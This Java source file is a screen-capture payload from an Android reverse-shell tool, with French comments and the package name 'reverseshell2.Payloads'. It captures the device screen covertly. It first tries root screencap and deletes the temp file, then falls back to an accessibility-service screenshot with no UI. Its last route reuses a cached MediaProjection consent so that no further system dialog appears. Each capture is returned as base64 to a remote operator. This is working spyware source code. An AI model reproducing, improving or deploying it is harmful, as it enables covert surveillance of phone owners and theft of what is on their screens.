package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.provider.Settings;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;

import com.example.reverseshell2.EbolaAccessibilityService;
import com.example.reverseshell2.ScreenshotActivity;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;

/**
 * Capture d'ecran de l'appareil, compatible protocole multi-client.
 *
 * Trois methodes, dans l'ordre :
 *  1. Root (silencieuse, sans UI) : "su -c screencap -p <fichier>" dans le cache
 *     prive de l'app ; le fichier est lu puis supprime immediatement.
 *  2. Service d'accessibilite (Android 11+, silencieuse, sans root ni overlay) :
 *     AccessibilityService.takeScreenshot, actif si l'utilisateur a active le
 *     service une seule fois dans les parametres.
 *  3. Repli MediaProjection (appareil non root plus ancien ou service
 *     d'accessibilite inactif) : lance ScreenshotActivity qui affiche le
 *     dialogue de consentement systeme, capture une image unique via
 *     VirtualDisplay/ImageReader puis se ferme. Le resultat est renvoye en
 *     base64 (PNG) via callback, jamais ecrit dans le stockage partage.
 *
 * [FIX] L'etat "capture en cours" ne peut plus rester bloque :
 *  - duree maximale totale (TOTAL_TIMEOUT_MS) : un essai oublie est solde et
 *    libere automatiquement (le lease est aussi verifie a chaque demande) ;
 *  - si l'activite de consentement n'a pas demarre (ecran de consentement
 *    impossible a afficher / activite bloquee), erreur explicite apres
 *    ACTIVITY_START_CHECK_MS au lieu de rester "en cours" indefiniment ;
 *  - chaque essai a un identifiant : un resultat tardif d'un ancien essai est
 *    ignore et ne peut ni ecraser une nouvelle capture ni appeler deux fois
 *    le callback.
 */
public class ScreenCapture {
    public static final String EXTRA_ATTEMPT_ID =
            "com.example.reverseshell2.SCREENSHOT_ATTEMPT";
    private static final String TAG = "ScreenCapture";
    private static final long ROOT_TIMEOUT_MS = 4000L;
    // Capture silencieuse non-root via AccessibilityService.takeScreenshot (API 30+).
    private static final long ACCESSIBILITY_TIMEOUT_MS = 6000L;
    private static final long PROJECTION_TIMEOUT_MS = 5000L;
    // Delai laisse a ScreenshotActivity pour demarrer apres startActivity.
    private static final long ACTIVITY_START_CHECK_MS = 4000L;
    // Duree max d'une capture complete (root max ~12 s + consentement 60 s + marge).
    // Garantit que l'etat "en cours" ne reste jamais bloque.
    private static final long TOTAL_TIMEOUT_MS = 90000L;

    public interface Callback {
        /** base64 PNG en cas de succes, sinon error decrit la cause. */
        void onResult(String base64, String error);
    }

    private static final Object LOCK = new Object();
    private static long nextAttemptId = 0L;
    private static long activeAttemptId = 0L;
    private static Callback activeCallback = null;
    private static long activeSinceMs = 0L;
    private static boolean consentActivityStarted = false;

    // [FIX v7] Consentement MediaProjection mis en cache pour la duree du
    // processus : apres le premier "Allow", les captures suivantes reutilisent
    // la meme MediaProjection sans redemander le dialogue systeme.
    private static final Object PROJECTION_LOCK = new Object();
    private static MediaProjection cachedProjection = null;

    private static Handler mainHandler() {
        return new Handler(Looper.getMainLooper());
    }

    /**
     * Lance une capture d'ecran asynchrone. Le callback est toujours appele
     * exactement une fois (succes base64 ou erreur).
     */
    public static void capture(final Context context, final Callback callback) {
        if (context == null || callback == null) {
            return;
        }
        final Context app = context.getApplicationContext() != null
                ? context.getApplicationContext() : context;

        final long attemptId;
        Callback staleCallback = null;
        String busyMessage = null;
        long now = SystemClock.elapsedRealtime();
        synchronized (LOCK) {
            if (activeAttemptId != 0L) {
                long elapsed = now - activeSinceMs;
                if (elapsed < TOTAL_TIMEOUT_MS) {
                    long remainSec = Math.max(1L,
                            (TOTAL_TIMEOUT_MS - elapsed + 999L) / 1000L);
                    busyMessage = "capture deja en cours (" + remainSec + "s restantes"
                            + (consentActivityStarted
                            ? ", repondez au dialogue sur l'appareil" : "")
                            + ")";
                } else {
                    // Essai precedent bloque au-dela du delai max : on le solde.
                    staleCallback = activeCallback;
                    activeAttemptId = 0L;
                    activeCallback = null;
                    consentActivityStarted = false;
                }
            }
            if (busyMessage == null) {
                attemptId = ++nextAttemptId;
                activeAttemptId = attemptId;
                activeCallback = callback;
                activeSinceMs = now;
                consentActivityStarted = false;
            } else {
                attemptId = 0L;
            }
        }
        if (busyMessage != null) {
            callback.onResult(null, busyMessage);
            return;
        }
        if (staleCallback != null) {
            try {
                staleCallback.onResult(null, "delai capture expire");
            } catch (Throwable ignored) {
            }
        }

        final Handler handler = mainHandler();
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                finish(attemptId, null,
                        "delai capture expire (consentement non accorde ?)");
            }
        }, TOTAL_TIMEOUT_MS);

        Thread worker = new Thread(new Runnable() {
            @Override
            public void run() {
                String b64 = null;
                try {
                    b64 = captureWithRoot(app);
                } catch (Throwable t) {
                    Log.w(TAG, "capture root indisponible: " + t);
                }
                if (b64 != null && !b64.isEmpty()) {
                    finish(attemptId, b64, null);
                    return;
                }
                // Repli non-root silencieux : service d'accessibilite (Android 11+,
                // canTakeScreenshot) -> aucune UI, aucun dialogue de consentement.
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    try {
                        b64 = AccessibilityScreenshot.capture(app, ACCESSIBILITY_TIMEOUT_MS);
                    } catch (Throwable t) {
                        Log.w(TAG, "capture accessibilite indisponible: " + t);
                        b64 = null;
                    }
                    if (b64 != null && !b64.isEmpty()) {
                        finish(attemptId, b64, null);
                        return;
                    }
                }
                // [FIX v7] Consentement MediaProjection deja accorde : capture
                // silencieuse directe, sans relancer ScreenshotActivity.
                if (hasCachedProjection()) {
                    String[] out = captureCachedProjection(app);
                    if (out[0] != null && !out[0].isEmpty()) {
                        finish(attemptId, out[0], null);
                        return;
                    }
                    String err = out[1] == null ? "capture projection echouee" : out[1];
                    Log.w(TAG, "projection en cache indisponible: " + err);
                    // Erreur d'ecran (eteint/protege) : inutile de redemander
                    // le consentement, on renvoie l'erreur explicite.
                    if (err.contains("aucune image capturee") || err.contains("dimensions")
                            || err.contains("encodage")) {
                        finish(attemptId, null, err);
                        return;
                    }
                    // Sinon (projection expiree/arretee) on retombe sur le
                    // dialogue de consentement pour renouveler l'autorisation.
                }
                // Repli non-root avec UI : consentement systeme via une activite transparente.
                handler.post(new Runnable() {
                    @Override
                    public void run() {
                        if (!isActive(attemptId)) {
                            return;
                        }
                        try {
                            Intent i = new Intent(app, ScreenshotActivity.class);
                            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                                    | Intent.FLAG_ACTIVITY_NO_ANIMATION
                                    | Intent.FLAG_ACTIVITY_EXCLUDE_FROM_RECENTS);
                            i.putExtra(EXTRA_ATTEMPT_ID, attemptId);
                            app.startActivity(i);
                        } catch (Throwable t) {
                            Log.w(TAG, "lancement consentement impossible: " + t);
                            finish(attemptId, null,
                                    "capture impossible (appareil non root et consentement "
                                            + "inaccessible: " + t.getMessage() + ")");
                            return;
                        }
                        // Verifie que l'activite a bien demarre : sinon on renvoie
                        // une erreur claire au lieu de laisser la capture "en cours".
                        handler.postDelayed(new Runnable() {
                            @Override
                            public void run() {
                                boolean started;
                                synchronized (LOCK) {
                                    started = activeAttemptId == attemptId
                                            && consentActivityStarted;
                                }
                                if (!started) {
                                    finish(attemptId, null, launchErrorMessage(app));
                                }
                            }
                        }, ACTIVITY_START_CHECK_MS);
                    }
                });
            }
        }, "screenshot-worker");
        worker.setDaemon(true);
        worker.start();
    }

    /** Appele par ScreenshotActivity des sa creation pour confirmer le demarrage. */
    public static void markActivityStarted(long attemptId) {
        synchronized (LOCK) {
            if (attemptId != 0L && attemptId == activeAttemptId) {
                consentActivityStarted = true;
            }
        }
    }

    /** Appele par ScreenshotActivity quand le repli MediaProjection se termine. */
    public static void completeFromActivity(long attemptId, String base64, String error) {
        finish(attemptId, base64, error);
    }

    private static boolean isActive(long attemptId) {
        synchronized (LOCK) {
            return attemptId != 0L && activeAttemptId == attemptId;
        }
    }

    /**
     * Message d'echec precis quand l'activite de consentement n'a pas demarre
     * (Android 10+ bloque les demarrages d'activite depuis l'arriere-plan sans
     * permission d'overlay ; Android 11+ peut eviter ce dialogue via le service
     * d'accessibilite, actif ou non).
     */
    private static String launchErrorMessage(Context app) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            boolean overlay = false;
            try {
                overlay = Settings.canDrawOverlays(app);
            } catch (Throwable ignored) {
            }
            boolean accActive = false;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                try {
                    accActive = EbolaAccessibilityService.isEnabled(app);
                } catch (Throwable ignored) {
                }
            }
            if (!overlay) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    if (accActive) {
                        return "capture impossible : le service d'accessibilite n'a pas pu capturer "
                                + "(ecran verrouille ou contenu securise) et le repli MediaProjection "
                                + "exige 'Afficher par-dessus les autres applications'";
                    }
                    return "dialogue de consentement impossible a afficher (non root) : activez "
                            + "le service d'accessibilite de l'app une seule fois pour des captures "
                            + "silencieuses, ou autorisez 'Afficher par-dessus les autres "
                            + "applications' pour le repli MediaProjection";
                }
                return "dialogue de consentement impossible a afficher "
                        + "(autorisez 'Afficher par-dessus les autres applications' pour l'app "
                        + "puis reessayez)";
            }
        }
        return "dialogue de consentement impossible a afficher (demarrage en arriere-plan bloque)";
    }

    /** Termine l'essai donne s'il est encore actif ; callback appele une seule fois. */
    private static void finish(long attemptId, String base64, String error) {
        Callback cb;
        synchronized (LOCK) {
            if (attemptId == 0L || activeAttemptId != attemptId) {
                return;
            }
            cb = activeCallback;
            activeAttemptId = 0L;
            activeCallback = null;
            consentActivityStarted = false;
        }
        if (cb == null) {
            return;
        }
        if (base64 != null && !base64.isEmpty()) {
            cb.onResult(base64, null);
        } else {
            cb.onResult(null, error == null ? "echec capture" : error);
        }
    }

    /* ------------------------------------------------------------------ */
    /* Methode 1 : root (screencap)                                       */
    /* ------------------------------------------------------------------ */
    private static String captureWithRoot(Context context) {
        File tmp = null;
        try {
            File cache = context.getCacheDir();
            if (cache == null) {
                return null;
            }
            if (!cache.exists()) {
                cache.mkdirs();
            }
            tmp = new File(cache, "sc_" + System.currentTimeMillis() + ".png");
            String path = tmp.getAbsolutePath();
            String quoted = "'" + path.replace("'", "'\\''") + "'";
            String[][] cmds = new String[][]{
                    {"su", "-c", "screencap -p " + quoted},
                    {"su", "0", "screencap", "-p", path},
                    {"/system/bin/screencap", "-p", path},
            };
            for (String[] cmd : cmds) {
                try {
                    if (tmp.exists()) {
                        tmp.delete();
                    }
                } catch (Throwable ignored) {
                }
                runQuiet(cmd, ROOT_TIMEOUT_MS);
                if (tmp.isFile() && tmp.length() > 8) {
                    byte[] data = readFile(tmp);
                    if (isPng(data)) {
                        return Base64.encodeToString(data, Base64.NO_WRAP);
                    }
                }
            }
            return null;
        } catch (Throwable t) {
            Log.w(TAG, "captureWithRoot: " + t);
            return null;
        } finally {
            if (tmp != null) {
                try {
                    tmp.delete();
                } catch (Throwable ignored) {
                }
            }
        }
    }

    private static int runQuiet(String[] cmd, long timeoutMs) {
        Process p = null;
        try {
            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.redirectErrorStream(true);
            p = pb.start();
            try {
                p.getOutputStream().close();
            } catch (Throwable ignored) {
            }
            final InputStream in = p.getInputStream();
            Thread drain = new Thread(new Runnable() {
                @Override
                public void run() {
                    try {
                        byte[] b = new byte[1024];
                        while (in.read(b) != -1) {
                            // vider le flux pour eviter tout blocage du processus
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        try {
                            in.close();
                        } catch (Throwable ignored) {
                        }
                    }
                }
            }, "sc-drain");
            drain.setDaemon(true);
            drain.start();
            long deadline = System.currentTimeMillis() + timeoutMs;
            while (System.currentTimeMillis() < deadline) {
                try {
                    return p.exitValue();
                } catch (IllegalThreadStateException running) {
                    try {
                        Thread.sleep(50L);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
            return -1;
        } catch (Throwable t) {
            return -1;
        } finally {
            if (p != null) {
                try {
                    p.destroy();
                } catch (Throwable ignored) {
                }
            }
        }
    }

    private static byte[] readFile(File f) throws Exception {
        FileInputStream in = new FileInputStream(f);
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[16384];
            int n;
            while ((n = in.read(buf)) != -1) {
                bos.write(buf, 0, n);
            }
            return bos.toByteArray();
        } finally {
            try {
                in.close();
            } catch (Throwable ignored) {
            }
        }
    }

    private static boolean isPng(byte[] data) {
        return data != null && data.length > 8
                && (data[0] & 0xFF) == 0x89
                && data[1] == 0x50
                && data[2] == 0x4E
                && data[3] == 0x47;
    }

    /* ------------------------------------------------------------------ */
    /* Methode 2 : MediaProjection (consentement systeme)                 */
    /* ------------------------------------------------------------------ */
    /** [FIX v7] vrai si un consentement MediaProjection est deja en cache. */
    public static boolean hasCachedProjection() {
        synchronized (PROJECTION_LOCK) {
            return cachedProjection != null;
        }
    }

    private static void clearCachedProjection(MediaProjection mp) {
        synchronized (PROJECTION_LOCK) {
            if (mp == null || cachedProjection == mp) {
                cachedProjection = null;
            }
        }
    }

    /** [FIX v7] cree (une seule fois) et memorise la MediaProjection issue du
     *  consentement systeme ; le callback onStop libere le cache si le systeme
     *  revoque l'autorisation. */
    private static MediaProjection getOrCreateProjection(Context context, int resultCode, Intent data) {
        synchronized (PROJECTION_LOCK) {
            if (cachedProjection != null) {
                return cachedProjection;
            }
        }
        try {
            MediaProjectionManager mpm = (MediaProjectionManager)
                    context.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            if (mpm == null) {
                return null;
            }
            final MediaProjection mp = mpm.getMediaProjection(resultCode, data);
            if (mp == null) {
                return null;
            }
            try {
                mp.registerCallback(new MediaProjection.Callback() {
                    @Override
                    public void onStop() {
                        clearCachedProjection(mp);
                    }
                }, new Handler(Looper.getMainLooper()));
            } catch (Throwable t) {
                Log.w(TAG, "registerCallback projection: " + t);
            }
            synchronized (PROJECTION_LOCK) {
                cachedProjection = mp;
            }
            return mp;
        } catch (Throwable t) {
            Log.w(TAG, "getMediaProjection: " + t);
            return null;
        }
    }

    /**
     * Capture une image via un consentement MediaProjection frais (appele par
     * ScreenshotActivity) puis memorise la projection pour les captures suivantes.
     * A appeler hors du thread UI.
     * Retourne {base64Png, null} en cas de succes, {null, message} sinon.
     */
    public static String[] captureProjection(Context context, int resultCode, Intent data) {
        MediaProjection mp = getOrCreateProjection(context, resultCode, data);
        if (mp == null) {
            return new String[]{null, "projection refusee par le systeme"};
        }
        return captureWithProjection(context, mp);
    }

    /**
     * [FIX v7] capture via la MediaProjection deja autorisee (aucun dialogue).
     * Retourne {base64Png, null} en cas de succes, {null, message} sinon.
     */
    public static String[] captureCachedProjection(Context context) {
        MediaProjection mp;
        synchronized (PROJECTION_LOCK) {
            mp = cachedProjection;
        }
        if (mp == null) {
            return new String[]{null, "aucune autorisation de projection en cache"};
        }
        return captureWithProjection(context, mp);
    }

    private static String[] captureWithProjection(Context context, MediaProjection mp) {
        VirtualDisplay vd = null;
        ImageReader reader = null;
        try {
            WindowManager wm = (WindowManager) context.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) {
                return new String[]{null, "WindowManager indisponible"};
            }
            int width;
            int height;
            int dpi;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                android.graphics.Rect bounds = wm.getMaximumWindowMetrics().getBounds();
                width = bounds.width();
                height = bounds.height();
                dpi = context.getResources().getDisplayMetrics().densityDpi;
            } else {
                DisplayMetrics dm = new DisplayMetrics();
                wm.getDefaultDisplay().getRealMetrics(dm);
                width = dm.widthPixels;
                height = dm.heightPixels;
                dpi = dm.densityDpi;
            }
            if (width <= 0 || height <= 0) {
                return new String[]{null, "dimensions ecran invalides"};
            }

            final int w = width;
            final int h = height;
            final Object lock = new Object();
            final Image[] holder = new Image[1];
            final Handler mainHandler = new Handler(Looper.getMainLooper());

            reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2);
            reader.setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
                @Override
                public void onImageAvailable(ImageReader r) {
                    Image img = null;
                    try {
                        img = r.acquireLatestImage();
                    } catch (Throwable ignored) {
                    }
                    if (img == null) {
                        return;
                    }
                    boolean keep = false;
                    synchronized (lock) {
                        if (holder[0] == null) {
                            holder[0] = img;
                            keep = true;
                            lock.notifyAll();
                        }
                    }
                    if (!keep) {
                        try {
                            img.close();
                        } catch (Throwable ignored) {
                        }
                    }
                }
            }, mainHandler);

            vd = mp.createVirtualDisplay("ebola-screen", w, h, dpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, mainHandler);

            Image image;
            synchronized (lock) {
                long deadline = System.currentTimeMillis() + PROJECTION_TIMEOUT_MS;
                while (holder[0] == null) {
                    long remaining = deadline - System.currentTimeMillis();
                    if (remaining <= 0) {
                        break;
                    }
                    try {
                        lock.wait(remaining);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
                image = holder[0];
                holder[0] = null;
            }
            if (image == null) {
                return new String[]{null, "aucune image capturee (ecran eteint ou protege ?)"};
            }
            try {
                Image.Plane plane = image.getPlanes()[0];
                ByteBuffer buffer = plane.getBuffer();
                int pixelStride = plane.getPixelStride();
                int rowStride = plane.getRowStride();
                int rowPadding = rowStride - pixelStride * w;
                int bmpWidth = w + Math.max(0, rowPadding) / pixelStride;
                Bitmap raw = Bitmap.createBitmap(bmpWidth, h, Bitmap.Config.ARGB_8888);
                raw.copyPixelsFromBuffer(buffer);
                Bitmap bmp = raw;
                if (bmpWidth != w) {
                    bmp = Bitmap.createBitmap(raw, 0, 0, w, h);
                    raw.recycle();
                }
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                bmp.compress(Bitmap.CompressFormat.PNG, 100, bos);
                bmp.recycle();
                byte[] png = bos.toByteArray();
                if (!isPng(png)) {
                    return new String[]{null, "encodage image invalide"};
                }
                return new String[]{Base64.encodeToString(png, Base64.NO_WRAP), null};
            } finally {
                try {
                    image.close();
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable t) {
            Log.e(TAG, "captureProjection error", t);
            // Projection revoquee/expiree : on libere le cache pour forcer un
            // nouveau consentement a la prochaine capture.
            clearCachedProjection(mp);
            return new String[]{null, "erreur capture: " + t.getMessage()};
        } finally {
            if (vd != null) {
                try {
                    vd.release();
                } catch (Throwable ignored) {
                }
            }
            if (reader != null) {
                try {
                    reader.close();
                } catch (Throwable ignored) {
                }
            }
            // [FIX v7] on ne stoppe PAS la MediaProjection : elle reste en cache
            // pour les captures suivantes sans nouveau dialogue systeme.
        }
    }
}
